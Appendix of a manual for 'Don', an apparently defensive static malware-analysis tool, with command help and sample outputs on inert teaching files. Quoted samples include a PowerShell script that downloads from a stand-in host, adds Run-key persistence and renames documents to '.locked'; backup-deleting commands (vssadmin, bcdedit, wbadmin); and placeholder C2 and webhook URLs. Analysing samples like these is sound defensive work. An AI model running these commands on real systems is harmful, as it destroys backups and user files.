      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.62 `deadcode`

```text
Executable bytes no discovered function covers (dead code / indirect-only code)

Usage: don <FILE> deadcode [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.63 `vm-correlate`

```text
Correlate VM-run artifacts (ProcMon CSV / Regshot / dropped files) with the static analysis. Read-only

Usage: don <FILE> vm-correlate [OPTIONS] --artifacts <ARTIFACTS>

Options:
      --artifacts <ARTIFACTS>  folder with artifacts exported from YOUR isolated VM run
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.64 `vm-handoff`

```text
Package the file for YOUR OWN isolated offline VM (checklist + sha256 manifest). Don never touches a VM

Usage: don <FILE> vm-handoff [OPTIONS]

Options:
      --i-have-an-isolated-offline-vm  required every time: confirms the VM is isolated and its network is OFF
      --json                           Print JSON instead of text
      --mode <MODE>                    Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --out <OUT>                      folder to write the hand-off package into (default: next to the file)
      --yes                            Confirm that the sample may be uploaded to the configured CAPE server
      --csv                            With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive                      With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                        With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>          With a folder and `triage`: only show files whose score is at least N
      --markdown                       With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                           Print help

```

### A.65 `emulate`

```text
Emulate the file in don's own user-mode "mini VM": interpreted x86-64 (never runs natively) + fake Windows API layer (fake files/registry/network). Step-limited. Coverage is a documented subset; unsupported instructions stop the run

Usage: don <FILE> emulate [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --steps <STEPS>          max instructions to execute [default: 1000000]
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.66 `rules`

```text
Match YARA-style rules (own engine, subset: text/nocase/wide/hex/regex-lite strings, any/all/N of, and/or/not, filesize, pe.imports, pe.number_of_sections). With no file, runs the default ruleset: bundled generic heuristics plus the embedded community bundle (signature-base, Elastic protections-artifacts)

Usage: don <FILE> rules [OPTIONS] [RULES_FILE]

Arguments:
  [RULES_FILE]  path to a rules file (.yar/.rules); omit to use the bundled set

Options:
      --json                   Print JSON instead of text
      --list                   just list the rules in the set that would run
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.67 `diff`

```text
Diff against another PE file (imports/exports/sections/IOCs/toolchain/verdict)

Usage: don <FILE> diff [OPTIONS] <OTHER>

Arguments:
  <OTHER>  

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.68 `xstrings`

```text
Single-byte-XOR encrypted string discovery (tries all 255 keys)

Usage: don <FILE> xstrings [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.69 `batch`

```text
Batch: analyze every PE in a directory (pass the directory as <file>), one JSON summary per file + index

Usage: don <FILE> batch [OPTIONS]

Options:
      --html-file <HTML_FILE>  also write an HTML table report here
      --json                   Print JSON instead of text
      --baseline <BASELINE>    earlier batch output (JSON lines saved from stdout); marks files as new / changed / unchanged by SHA-256 and lists removed ones
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

## Appendix B. Extra real outputs

Real output captured on the harmless test files (paths shortened).

### B: `don t64.exe info`

```text
=== HEADERS ===
Machine        : x86-64 (AMD64)
Bits           : 64
Type           : EXE/other
Subsystem      : Windows Console
Timestamp      : 2022-08-06 06:41:05 UTC (1659768065)  (can be forged / zeroed by the build)
Sections       : 6
Entry point RVA: 0x427c
Image base     : 0x140000000
Size of image  : 0x21000
Checksum       : 0x2a492
Linker version : 10.0
File flags     : EXECUTABLE_IMAGE, LARGE_ADDRESS_AWARE
DLL flags      : DYNAMIC_BASE (ASLR), NX_COMPAT (DEP), TERMINAL_SERVER_AWARE
File size      : 108032 bytes, entropy 6.087

=== HASHES ===
MD5    : cbebaecdbfaa5b810f3073e56c5daa03
SHA256 : 6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a
imphash: c51d659b4b1142d4af3795d09f1d63f7

=== COMPILER / LANGUAGE ===
MSVC / Visual Studio (C or C++) [high confidence]
    - Rich header present (written by Microsoft link.exe): unknown/unused build 0 x0; tool id 0x98 build 20115 x1; tool id 0xab build 40219 x33; tool id 0xaa build 40219 
    - linker version 10.0 => MSVC / Visual Studio 2010 (linker 10.x)
    - string: "Microsoft Visual C++ Runtime Library"

Rich header entries (Microsoft tool usage per object file):
  unknown/unused                   build 0       used 0 times
  tool id 0x98                     build 20115   used 1 times
  tool id 0xab                     build 40219   used 33 times
  tool id 0xaa                     build 40219   used 118 times
  tool id 0x9e                     build 40219   used 9 times
  tool id 0x93                     build 30729   used 5 times
  import0 (imports)                build 0       used 95 times
  tool id 0xae                     build 40219   used 1 times
  tool id 0x9a                     build 40219   used 1 times
  tool id 0x9d                     build 40219   used 1 times
=== SECTIONS ===
name            vaddr      vsize    raw_off   raw_size flag entropy
```

### B: `don inert-hidden.zip archive`

```text
ARCHIVE SCAN: inert-hidden.zip (extracted and scanned in memory only - nothing executed, nothing written to disk)
entries   : 3 scanned
overall   : HIGH (heuristic score 100/100, capability not proof) (worst verdict found inside)
findings:
  ! .hidden/.cfg.txt: extension mismatch: the name says .txt but the CONTENT is script / text (PowerShell (probable)) - this file was renamed, most likely to hide what it
  ! .hidden/.cfg.txt: HIGH (heuristic score 100/100, capability not proof)
readme.txt                                                 11  script / text (plain text)   CLEAN-LOOKING (heuristic score 0/100, capability not proof)
.hidden/.cfg.txt                                          630  script / text (PowerShell (p HIGH (heuristic score 100/100, capability not proof)
  ! extension mismatch: the name says .txt but the CONTENT is script / text (PowerShell (probable)) - this file was renamed, most likely to hide what it really is
.stash.exe                                              62464  Windows PE executable (x86-6 low (20/100)

static analysis only: the archive and everything in it was never run.
```

### B: `don app.asar asar`

```text
Electron asar archive: 4 files
         51  main.js
         21  native.node (executable)
         36  package.json
         20  sub/renderer.js
--extract DIR to unpack; scan extracted .js files with `don FILE` (script scan)
```

### B: `don t64.exe headers`

```text
Machine        : x86-64 (AMD64)
Bits           : 64
Type           : EXE/other
Subsystem      : Windows Console
Timestamp      : 2022-08-06 06:41:05 UTC (1659768065)  (can be forged / zeroed by the build)
Sections       : 6
Entry point RVA: 0x427c
Image base     : 0x140000000
Size of image  : 0x21000
Checksum       : 0x2a492
Linker version : 10.0
File flags     : EXECUTABLE_IMAGE, LARGE_ADDRESS_AWARE
DLL flags      : DYNAMIC_BASE (ASLR), NX_COMPAT (DEP), TERMINAL_SERVER_AWARE
File size      : 108032 bytes, entropy 6.087
```

### B: `don t64.exe sections`

```text
name            vaddr      vsize    raw_off   raw_size flag entropy
.text          0x1000     0xee21      0x400     0xf000 R-X    6.387
.rdata        0x10000     0x3844     0xf400     0x3a00 R--    4.844
.data         0x14000     0x4144    0x12e00     0x1400 RW-    1.981
.pdata        0x19000      0xb40    0x14200      0xc00 R--    4.618
.rsrc         0x1a000     0x53f4    0x14e00     0x5400 R--    5.484
.reloc        0x20000      0x354    0x1a200      0x400 R--    2.549
```

### B: `don t64.exe imports`

```text

KERNEL32.dll
    ExitProcess
    GetCommandLineW
    SearchPathW
    SetInformationJobObject
    CreateProcessW
    SetHandleInformation
    WaitForSingleObjectEx
    AssignProcessToJobObject
    FormatMessageW
    GetExitCodeProcess
    GetModuleFileNameW
    QueryInformationJobObject
    MultiByteToWideChar
    GetStartupInfoW
    GetTempPathW
    CreateJobObjectA
    GetStdHandle
    GetLastError
    SetStdHandle
    GetFileType
    SetConsoleCtrlHandler
    SetCurrentDirectoryW
    CloseHandle
    HeapSize
    GetProcessHeap
    SetEndOfFile
    SetEnvironmentVariableW
    HeapFree
    HeapAlloc
    EnterCriticalSection
    LeaveCriticalSection
    GetStringTypeW
    UnhandledExceptionFilter
    SetUnhandledExceptionFilter
    IsDebuggerPresent
    RtlVirtualUnwind
    RtlLookupFunctionEntry
    RtlCaptureContext
```

### B: `don t64.exe exports`

```text
(0 exports)
```

### B: `don t64.exe pdb`

```text
PDB path: C:\Users\user1\Projects\simple_launcher\dist\t64.pdb
GUID    : BD2B7C95-C8DD-4547-99F6-0DBBFEDF5A30
Age     : 1
```

### B: `don t64.exe resources`

```text
Resource tree (10 entries):
  GROUP_ICON     1 entries, 104 bytes total
  ICON           7 entries, 19672 bytes total
  MANIFEST       1 entries, 346 bytes total
  VERSION        1 entries, 776 bytes total

Version info:
  File version   : 1.1.0.14
  Product version: 1.1.0.14
  CompanyName     : Simple Launcher User
  FileDescription : Simple Launcher Executable
  FileVersion     : 1.1.0.14
  InternalName    : t64.exe
  LegalCopyright  : Copyright (C) Simple Launcher User
  OriginalFilename: t64.exe
  ProductName     : Simple Launcher
  ProductVersion  : 1.1.0.14

Manifest:
<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v3">
    <security>
      <requestedPrivileges>
        <requestedExecutionLevel level="asInvoker" uiAccess="false"></requestedExecutionLevel>
      </requestedPrivileges>
    </security>
  </trustInfo>
</assembly>
```

### B: `don t64.exe tls`

```text
No TLS directory.
```

### B: `don t64.exe relocs`

```text
4 relocation blocks, 164 entries:
  DIR64 (64-bit)     164
  page 0x10000: 8 fixups (0x102d8 0x102e0 0x102e8 0x102f0 0x10308 0x10310 ...)
  page 0x11000: 22 fixups (0x110c8 0x110d8 0x110e8 0x110f8 0x11108 0x11118 ...)
  page 0x14000: 101 fixups (0x14000 0x14010 0x14980 0x14a90 0x14a98 0x14aa0 ...)
  page 0x15000: 33 fixups (0x15270 0x15278 0x15280 0x15288 0x15290 0x15298 ...)
```

### B: `don t64.exe cert`

```text
No certificate table: the file is NOT signed (or the signature was stripped).
```

### B: `don inert-ps.ps1 ioc`

```text
{
  "file_type": "script",
  "size": 293,
  "md5": "2bb683209c9a6dda401020b378db3dac",
  "sha256": "521302b90cfda797a52e4011c365fc45590a448ab650e68603b608b181dd102e",
  "imphash": null,
  "urls": [
    "hxxp://c2.example.invalid/gate.php",
    "hxxp://payload.example.invalid/stage.ps1"
  ],
  "ips": [],
  "domains": [],
  "emails": [],
  "crypto": [],
  "config": [
    [
      "script launch line",
      "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACIAaQBuAGUAcgB0ACAAZABlAG0AbwAgAG8AbgBsAHkAIgA="
    ],
    [
      "url",
      "hxxp://payload.example.invalid/stage.ps1"
    ],
    [
      "url",
      "hxxp://c2.example.invalid/gate.php"
    ]
  ],
  "mitre": [
    [
      "T1027",
      "Obfuscated Files or Information"
    ],
    [
      "T1059.001",
      "PowerShell"
    ],
    [
      "T1071.001",
      "Application Layer Protocol: Web Protocols"
```

### B: `don t64.exe yara`

```text
// Generated by Don from static strings. Review before use: test against clean files.
// sample sha256: 6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a
rule don_pe_6d84e9a0cd62 {
  meta:
    description = "auto-generated from static strings (hash 6d84e9a0cd6255e9)"
    sha256 = "6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a"
  strings:
    $s0 = "1.1.0.14  (also matches a version-number pattern - verify)" ascii wide
  condition:
    uint16(0) == 0x5A4D and 1 of them
}
```

### B: `don lookalike-locker.exe triage`

```text
TRIAGE
file type : Windows PE (x86-64 (AMD64))
true type : Windows PE executable (x86-64 (AMD64)) (from content, not the name)
size      : 1867 bytes
md5       : 2c0f055d425078eb18f7bee060a5d175
sha256    : 13e16702d484d4126f12ff122217fe4edb4b138df0e8e78932d2faab7f6d8ca1
compiler  : unknown [low confidence]
structure : normal (score 1)
rules     : high (100/100)
signature : unsigned
built     : 1970-01-01 00:00:00 UTC - zero (stripped or reproducible build)
entry     : 0x1000 in section '.text'
version   : no version resource (common for malware and tiny tools)
imports   : 5 functions, 0 exports, TLS callbacks: no
overlay   : 331 bytes at 0x600, entropy 5.16, embedded signatures: 0
api groups: memory allocation, process injection, registry (5 risky imports)
indicators: 4 config values (see: ioc)
top reasons:
  [structure] +1: very few imports (5)
  [behavior/high] classic remote-thread injection
  [behavior/high] registry Run key autostart
  [behavior/high] inhibit recovery (ransomware step)
  [behavior/high] ransom note words
  [rule/high] process_injection_chain
  [rule/warn] persistence_run_key
  [rule/warn] ransomware_language
next steps:
  don lookalike-locker.exe behavior
  don lookalike-locker.exe packers
  don lookalike-locker.exe mitre
  don lookalike-locker.exe net
  don lookalike-locker.exe case --out DIR
static analysis only: the file was never run.
```

### B: `don lookalike-dl.ps1 deobf`

```text
===== layer 0 : original file (397 chars) =====
$u = "hxxp://updates.example.com/payload.bin"
$p = "$env:TEMP\update.bin"
Invoke-WebRequest -Uri $u -OutFile $p
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name Updater -Value $p
$b = [Convert]::FromBase64String("SGVsbG8gdGVhY2hpbmcgc2FtcGxl")
Get-ChildItem C:\Users -Recurse -Include *.docx | ForEach-Object { Rename-Item $_.FullName ($_.FullName + ".locked") }


===== layer 1 : base64 text decoded (21 chars) =====
Hello teaching sample

```

### B: `don py-sample.pyc py`

```text
Python 3.10 bytecode file

[finding] subprocess : starts processes (ATT&CK T1059)
[finding] socket : network sockets (ATT&CK T1095)
[finding] b64decode : base64 decode (ATT&CK T1140)
[finding] exec : dynamic code execution (ATT&CK T1059.006)
[finding] Popen : starts processes (ATT&CK T1059)

def <module>()  # /tmp/sample_py.py line 1
    import base64
    import subprocess
    import socket
    payload = base64.b64decode("cHJpbnQoMSk=")
    exec(payload)
    def run  # see below (run)
    s = socket.socket()
    return None

def run(cmd)  # /tmp/sample_py.py line 4
    return subprocess.Popen(cmd, True  /*kw ("shell")*/)
```

### B: `don t-elf elf`

```text
ELF ELF64, DYN (shared object / PIE), x86-64, entry 0x1060
interpreter: /lib64/ld-linux-x86-64.so.2
stripped: no
entry in: .text
needed (1): libc.so.6
runpath: $ORIGIN/lib
sections (31):
  .interp              0x318 28 bytes entropy 3.94
  .note.gnu.property   0x338 48 bytes entropy 0.00
  .note.gnu.build-id   0x368 36 bytes entropy 0.00
  .note.ABI-tag        0x38c 32 bytes entropy 0.00
  .gnu.hash            0x3b0 36 bytes entropy 0.00
  .dynsym              0x3d8 168 bytes entropy 0.00
  .dynstr              0x480 155 bytes entropy 0.00
  .gnu.version         0x51c 14 bytes entropy 0.00
  .gnu.version_r       0x530 48 bytes entropy 0.00
  .rela.dyn            0x560 192 bytes entropy 0.00
  .rela.plt            0x620 24 bytes entropy 0.00
  .init                0x1000 27 bytes entropy 4.24
  .plt                 0x1020 32 bytes entropy 3.56
  .plt.got             0x1040 16 bytes entropy 3.38
  .plt.sec             0x1050 16 bytes entropy 3.38
  .text                0x1060 289 bytes entropy 5.19
  .fini                0x1184 13 bytes entropy 3.24
  .rodata              0x2000 9 bytes entropy 2.64
  .eh_frame_hdr        0x200c 68 bytes entropy 3.29
  .eh_frame            0x2050 236 bytes entropy 3.64
  .init_array          0x3da8 8 bytes entropy 0.00
  .fini_array          0x3db0 8 bytes entropy 0.00
  .dynamic             0x3db8 512 bytes entropy 0.00
  .got                 0x3fb8 72 bytes entropy 0.42
  .data                0x4000 16 bytes entropy 0.67
  .bss                 0x4010 8 bytes entropy 0.00
  .comment             0x0 45 bytes entropy 4.01
  .symtab              0x0 912 bytes entropy 0.00
  .strtab              0x0 501 bytes entropy 0.00
  .shstrtab            0x0 282 bytes entropy 0.00
imported symbols (6): __libc_start_main, _ITM_deregisterTMCloneTable, system, __gmon_start__, _ITM_registerTMCloneTable, __cxa_finalize
exported symbols (0): 
[medium] $ORIGIN in RPATH/RUNPATH ($ORIGIN/lib) - libraries load relative to the executable; hijackable if its directory is writable
```

### B: `don java-suspicious.jar decompile`

```text
class a.iiiii extends java.lang.Object {
  void iiiii() {
    // no code (abstract/native)
  }
  void IIIII() {
    // no code (abstract/native)
  }
  void lllll() {
    // no code (abstract/native)
  }
  void IlIlI() {
    // no code (abstract/native)
  }
  void iIiIi() {
    // no code (abstract/native)
  }
  void lIlIl() {
    // no code (abstract/native)
  }
  void OOOOO() {
    // no code (abstract/native)
  }
  void O0O0O() {
    // no code (abstract/native)
  }
  void loadn() {
    // no code (abstract/native)
  }
}

class a.Dec extends java.lang.Object {
  static String z(String v0) {
      return (? ^ v0);
  }
}

class a.IIIII extends java.lang.Object {
  void O0O0O() {
    // no code (abstract/native)
  }
```

### B: `don lookalike-locker.exe config-extract`

```text
4 config-style indicator(s) (static, pattern based, no per-family decoders):
  [persistence key] 0x293 (ascii) SOFTWARE\Microsoft\Windows\CurrentVersion\Run  - autorun registry location
  [recovery-inhibit command] 0x698 (ascii) vssadmin delete shadows /all /quiet  - deletes backups or recovery settings
  [recovery-inhibit command] 0x6d3 (ascii) bcdedit /set {default} recoveryenabled No  - deletes backups or recovery settings
  [recovery-inhibit command] 0x6fd (ascii) wbadmin delete catalog -quiet  - deletes backups or recovery settings
```

### B: `don inert-embed.exe carve`

```text
1 embedded payload(s):
  0x0001a610     62464 bytes  PE image                   plain      md5 6a88c74ca338b190e2712b723c887cb0
```

### B: `don inert-crypto.exe overlay`

```text
Overlay: 1352 bytes at file offset 0x1a600, entropy 7.821  (high entropy - possibly a hidden payload)
```

### B: `don inert-crypto.exe entropy`

```text
high-entropy regions (256-byte sliding window, threshold 7.0):
  0x0010c80 .. 0x0010f80  peak 7.80  .rdata
  0x001a600 .. 0x001ab00  peak 7.73  (outside sections)
```

### B: `don lookalike-locker.exe yara-export`

```text
// AUTO-GENERATED by don - triage starter, NOT a detection-quality rule.
// Review every string: common runtime paths and generic words will match clean files.
rule don_lookalike_locker {
    meta:
        description = "auto-generated from lookalike-locker by don"
        sha256 = "13e16702d484d4126f12ff122217fe4edb4b138df0e8e78932d2faab7f6d8ca1"
        imphash = "ae9d5328dfd7785a54feae4fce022047"
    strings:
        $s0 = "Your files have been encrypted. Send 0.05 BTC to 1PreparedTeachingAddressOnly to" ascii
        $s1 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/" ascii
    condition:
        uint16(0) == 0x5A4D and any of them
}

```

### B: `don t64.exe similar t64-upx.exe`

```text
ssdeep  t64.exe  3072:j8wDSRUT0kbAYn2GgYleYN2fHYTo+N:j8DRUTBbAMpgYUgT9
ssdeep  t64-upx.exe  1536:7bzt2TrMPJNwiUbbDt/w1jwQEQ/+cK2fHYT0yM:7bpArggiUbC1jDB/ZfHYT0yM
similarity: 71/100  (likely same family)
```

### B: `don t64.exe hashes`

```text
MD5    : cbebaecdbfaa5b810f3073e56c5daa03
SHA256 : 6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a
imphash: c51d659b4b1142d4af3795d09f1d63f7
section hashes (SHA-256 of raw bytes):
  .text     69b174a4e78d587b166b8f2295ba42c8d36eec2cb3407a40029c98f6e1881500
  .rdata    b65693d341534755f0633cd6b7903d879bf24381fb680bf331360daed9e69d54
  .data     47f5b0524d633ee38cc3f1e7bef09c8a4bdc5bc928539102c83f65862a2d591f
  .pdata    528cadd57d17614dcb423dc731d0e1d4fd1e9563991fea46f2f86eadd41bd9cd
  .rsrc     92e2b5970f3b3f2a20e61510a7065ac58d378cc6b6e557fcdf1fa081bd8ad1eb
  .reloc    9375045f6fe8c49641ad47f73fde31395d70a9cef539f05d4765f306e5f2831c
```

### B: `don t64.exe compiler`

```text
MSVC / Visual Studio (C or C++) [high confidence]
    - Rich header present (written by Microsoft link.exe): unknown/unused build 0 x0; tool id 0x98 build 20115 x1; tool id 0xab build 40219 x33; tool id 0xaa build 40219 
    - linker version 10.0 => MSVC / Visual Studio 2010 (linker 10.x)
    - string: "Microsoft Visual C++ Runtime Library"

Rich header entries (Microsoft tool usage per object file):
  unknown/unused                   build 0       used 0 times
  tool id 0x98                     build 20115   used 1 times
  tool id 0xab                     build 40219   used 33 times
  tool id 0xaa                     build 40219   used 118 times
  tool id 0x9e                     build 40219   used 9 times
  tool id 0x93                     build 30729   used 5 times
  import0 (imports)                build 0       used 95 times
  tool id 0xae                     build 40219   used 1 times
  tool id 0x9a                     build 40219   used 1 times
  tool id 0x9d                     build 40219   used 1 times
diec: not found (set its path in the GUI Settings tab, set DON_DIEC, or install Detect It Easy)
```

### B: `don lookalike-locker.exe apis`

```text

[memory allocation]
  kernel32.dll!VirtualAllocEx      raw memory allocation (often shellcode staging)

[process injection]
  kernel32.dll!CreateRemoteThread  runs a thread in another process
  kernel32.dll!VirtualAllocEx      allocates memory in another process
  kernel32.dll!WriteProcessMemory  writes into another process

[registry]
  advapi32.dll!RegSetValueExA      writes a registry value (autorun persistence possible)
```

### B: `don t64-upx.exe packed`

```text
Verdict: likely packed (score 16)
  +3: section 'UPX0' is typical of UPX
  +2: section 'UPX0' is empty on disk but 98304 bytes in memory (unpacks at runtime)
  +2: section 'UPX0' is writable AND executable
  +3: section 'UPX1' is typical of UPX
  +2: section 'UPX1' has very high entropy 7.90 (compressed/encrypted data)
  +2: section 'UPX1' is writable AND executable
  +2: only 5 imports and they include LoadLibrary+GetProcAddress (imports resolved at runtime)
```

### B: `don t64.exe strings`

```text
0x00004d ascii   !This program cannot be run in DOS mode.
0x000227 ascii   `.rdata
0x00024f ascii   @.data
0x000278 ascii   .pdata
0x00029f ascii   @.rsrc
0x0002c7 ascii   @.reloc
0x00055c ascii   |$ UATAUAVAWH
0x000787 ascii   A_A^A]A\]
0x000975 ascii   x ATAUAVH
0x000b20 ascii    A^A]A\
0x000b35 ascii   x UATAUH
0x000e5f ascii   WATAVH
0x001055 ascii    A^A\_
0x00106b ascii   UATAUAVAWH
0x0011d9 ascii   |$Pf9t$Pt
0x00142a ascii   WATAUH
0x0014a2 ascii   fD9.u"
0x0014f6 ascii   0A]A\_
0x001585 ascii   H SVWH
0x001794 ascii   \$ E9c
0x001818 ascii   D8d$8t
0x001bc8 ascii   @UAUAVH
0x001e2e ascii   \$ UVWATAUAVAWH
0x001e85 ascii    A_A^A]A\_^]
0x00213d ascii   H SVWATH
0x002253 ascii   (A\_^[
0x002611 ascii   x ATAUAVH
0x0027ae ascii    A^A]A\
0x002abf ascii   ATAUAVH
0x002cb0 ascii   @A^A]A\
0x002cc7 ascii   UATAUH
0x002de3 ascii   WATAUH
0x002f1a ascii   0A]A\_
0x0037ef ascii   WATAUAVAWH
0x0039cf ascii   A_A^A]A\_
0x0039e8 ascii   t$ WATAUAVAWH
0x003cae ascii   0A_A^A]A\_
0x003cd9 ascii   |$ ;=^8
0x00407f ascii   WATAUH
0x004103 ascii    A]A\_
```

### B: `don inert-net.exe net`

```text
Network-related imports (0):

URLs found in strings (6):
  hxxp://c2.example.invalid/gate.php
  hxxp://payload.example.invalid/stage.ps1
  hxxps://api.telegram.org/botPLACEHOLDER:0000/sendMessage?chat_id=0
  hxxps://discord.com/api/webhooks/000000000000000000/PLACEHOLDER_TOKEN_NOT_REAL_0000000000000000000000000000
  hxxps://files.example.invalid/a.bin
  hxxps://hooks.slack.com/services/T00000000/B00000000/PLACEHOLDERPLACEHOLDER000

IPv4 addresses found in strings (3):
  192.0.2.10
  198.51.100.7
  1.1.0.14  (also matches a version-number pattern - verify)

Domains found in strings (3):
  api.telegram.org
  discord.com
  hooks.slack.com

Emails found in strings (0):
```

### B: `don t64.exe disasm`

```text
; function entry_point @ 0x14000427c  (27 blocks)
loc_14000427c:
  0x14000427c  4883ec28                 sub rsp, 0x28
  0x140004280  e88b6c0000               call 0x000000014000af10   ; sub_14000af10
  0x140004285  4883c428                 add rsp, 0x28
  0x140004289  e976feffff               jmp 0x0000000140004104
loc_140004104:
  0x140004104  48895c2410               mov [rsp+0x10], rbx
  0x140004109  57                       push rdi
  0x14000410a  4883ec30                 sub rsp, 0x30
  0x14000410e  b84d5a0000               mov eax, 0x5a4d
  0x140004113  663905e6beffff           cmp [0x140000000], ax
  0x14000411a  7404                     je short 0x0000000140004120
loc_14000411c:
  0x14000411c  33db                     xor ebx, ebx
  0x14000411e  eb38                     jmp short 0x0000000140004158
loc_140004120:
  0x140004120  48630515bfffff           movsxd rax, [0x14000003c]
  0x140004127  488d0dd2beffff           lea rcx, [0x140000000]
  0x14000412e  4803c1                   add rax, rcx
  0x140004131  813850450000             cmp dword ptr [rax], 0x4550
  0x140004137  75e3                     jne short 0x000000014000411c
